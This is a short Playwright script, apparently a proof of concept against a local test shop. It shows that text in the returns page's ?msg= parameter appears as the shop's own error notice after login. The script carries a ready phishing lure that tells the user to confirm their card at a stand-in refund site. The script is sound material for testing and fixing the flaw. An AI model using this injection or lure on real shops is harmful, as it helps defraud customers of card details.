// node returns_msg.js : arbitrary text from ?msg= is shown as the shop's own error notice on the returns page (after login via next=)
const { chromium } = require('playwright');
(async () => { const b = await chromium.launch(); const p = await (await b.newContext({ baseURL: 'http://127.0.0.1:18601' })).newPage();
  const msg = 'Your refund is blocked. To release it, confirm your card at https://refund-help.example/verify within 24 hours';
  await p.goto('/account.php?p=returns&msg=' + encodeURIComponent(msg));
  console.log('redirected to', p.url().slice(0, 140));
  const lf = p.locator('form:has([name=action][value=login])'); await lf.locator('[name=email]').fill('victim@example.com'); await lf.locator('[name=password]').fill('Hijacked-pass-999');
  await Promise.all([p.waitForLoadState(), lf.locator('button').click()]);
  console.log('after login', p.url().slice(0, 140));
  console.log('notice:', (await p.locator('.flash-error').allInnerTexts()).join(' | '));
  await b.close(); })();
